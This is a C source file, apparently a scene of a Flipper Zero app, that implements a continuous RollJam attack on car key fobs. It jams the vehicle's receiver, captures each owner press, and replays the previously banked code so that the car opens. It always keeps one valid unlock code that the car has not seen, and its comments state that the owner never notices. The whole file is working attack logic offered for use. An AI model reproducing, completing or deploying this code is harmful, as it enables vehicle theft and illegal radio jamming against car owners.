#include "rolljam_scene.h"
#include "../helpers/rolljam_receiver.h"
#include "../helpers/rolljam_cc1101_ext.h"
#include "../helpers/rolljam_decode.h"
#include <stdio.h>
#include <string.h>

// Continuous RollJam: keep one valid, car-unseen code "banked" at all times.
// Each cycle: jam so the car misses the owner's press, capture that press, stop
// jamming, replay the PREVIOUSLY banked code (the car opens one step behind),
// then bank the just-captured code and resume jamming. The owner never notices
// the one-press lag; the attacker always holds a fresh, unused unlock. Entered
// from Phase 3 when Continuous = On, with signal_second already holding the
// first banked code (the 2nd capture the car never saw).

static bool     s_seeding = false;
static uint16_t s_opens   = 0;

static void continuous_draw(RollJamApp* app) {
    char l1[32], l2[28];
    widget_reset(app->widget);
    widget_add_string_element(
        app->widget, 64, 2, AlignCenter, AlignTop, FontPrimary, "Continuous RJ");

    snprintf(l1, sizeof(l1), "Opened x%d  held:%s",
             (int)s_opens, app->signal_second.valid ? "yes" : "no");
    widget_add_string_element(
        app->widget, 64, 16, AlignCenter, AlignTop, FontSecondary, l1);

    snprintf(l2, sizeof(l2), "%s jam  %d dBm",
             app->jamming_active ? "ON" : "off", (int)rolljam_capture_get_rssi());
    widget_add_string_element(
        app->widget, 64, 28, AlignCenter, AlignTop, FontSecondary, l2);

    const char* hint = s_seeding ? "Calibrating..." : "PRESS KEYFOB";
    widget_add_string_element(
        app->widget, 64, 42, AlignCenter, AlignTop, FontPrimary, hint);
    widget_add_string_element(
        app->widget, 64, 56, AlignCenter, AlignTop, FontSecondary, "[BACK] stop");
}

// Jam (if not already) and begin capturing the next press into signal_first;
// the banked code lives in signal_second. memset forces capture_start to target
// signal_first, and re-seeds the squelch against the now-active jammer.
static void continuous_arm(RollJamApp* app) {
    memset(&app->signal_first, 0, sizeof(RawSignal));
    rolljam_jammer_start(app);
    furi_delay_ms(200);
    rolljam_capture_start(app);
    s_seeding = true;
}

static void continuous_timer_callback(void* context) {
    RollJamApp* app = context;
    rolljam_capture_sample_rssi(app);

    static uint8_t redraw = 0;
    if(++redraw >= 4) { redraw = 0; continuous_draw(app); }

    if(s_seeding) {
        if(rolljam_capture_seed_ready()) { s_seeding = false; continuous_draw(app); }
        return;
    }

    if(app->signal_first.size >= 20 && rolljam_signal_is_valid(&app->signal_first)) {
        view_dispatcher_send_custom_event(app->view_dispatcher, RollJamEventContinuousCaptured);
    }
}

void rolljam_scene_continuous_on_enter(void* context) {
    RollJamApp* app = context;
    s_opens = 0;

    continuous_draw(app);
    view_dispatcher_switch_to_view(app->view_dispatcher, RollJamViewWidget);

    continuous_arm(app);
    notification_message(app->notification, &sequence_blink_green_100);

    FuriTimer* timer = furi_timer_alloc(continuous_timer_callback, FuriTimerTypePeriodic, app);
    furi_timer_start(timer, 10);
    scene_manager_set_scene_state(app->scene_manager, RollJamSceneContinuous, (uint32_t)timer);

    FURI_LOG_I(TAG, "Continuous RollJam: armed, bank=%s",
               app->signal_second.valid ? "valid" : "none");
}

bool rolljam_scene_continuous_on_event(void* context, SceneManagerEvent event) {
    RollJamApp* app = context;

    if(event.type == SceneManagerEventTypeCustom) {
        if(event.event == RollJamEventContinuousCaptured) {
            rolljam_capture_set_armed(false);
            rolljam_capture_stop(app);

            if(!rolljam_signal_is_valid(&app->signal_first)) {
                memset(&app->signal_first, 0, sizeof(RawSignal));
                rolljam_capture_start(app); // jammer still on; just re-arm RX
                s_seeding = true;
                return true;
            }

            rolljam_signal_cleanup(&app->signal_first);
            app->signal_first.valid = true;

            // Stop jamming and replay the PREVIOUSLY banked code — car opens.
            rolljam_jammer_stop(app);
            furi_delay_ms(400);
            if(app->signal_second.valid && app->signal_second.size > 0) {
                rolljam_transmit_signal(app, &app->signal_second);
                s_opens++;
                notification_message(app->notification, &sequence_success);
                FURI_LOG_I(TAG, "Continuous: replayed bank, opens=%d", (int)s_opens);
            }

            // Bank the just-captured code as the new held unlock.
            memcpy(&app->signal_second, &app->signal_first, sizeof(RawSignal));
            app->signal_second.valid = true;

            continuous_draw(app);

            // Resume jamming + capture the next press.
            continuous_arm(app);
            return true;
        }
    } else if(event.type == SceneManagerEventTypeBack) {
        FURI_LOG_I(TAG, "Continuous RollJam: stop (opens=%d)", (int)s_opens);
        rolljam_capture_stop(app);
        rolljam_jammer_stop(app);
        rolljam_radio_close(app);
        scene_manager_search_and_switch_to_another_scene(app->scene_manager, RollJamSceneMenu);
        return true;
    }
    return false;
}

void rolljam_scene_continuous_on_exit(void* context) {
    RollJamApp* app = context;
    FuriTimer* timer =
        (FuriTimer*)scene_manager_get_scene_state(app->scene_manager, RollJamSceneContinuous);
    if(timer) {
        furi_timer_stop(timer);
        furi_timer_free(timer);
    }
    if(app->raw_capture_active) rolljam_capture_stop(app);
    rolljam_jammer_stop(app);
    s_seeding = false;
    widget_reset(app->widget);
}
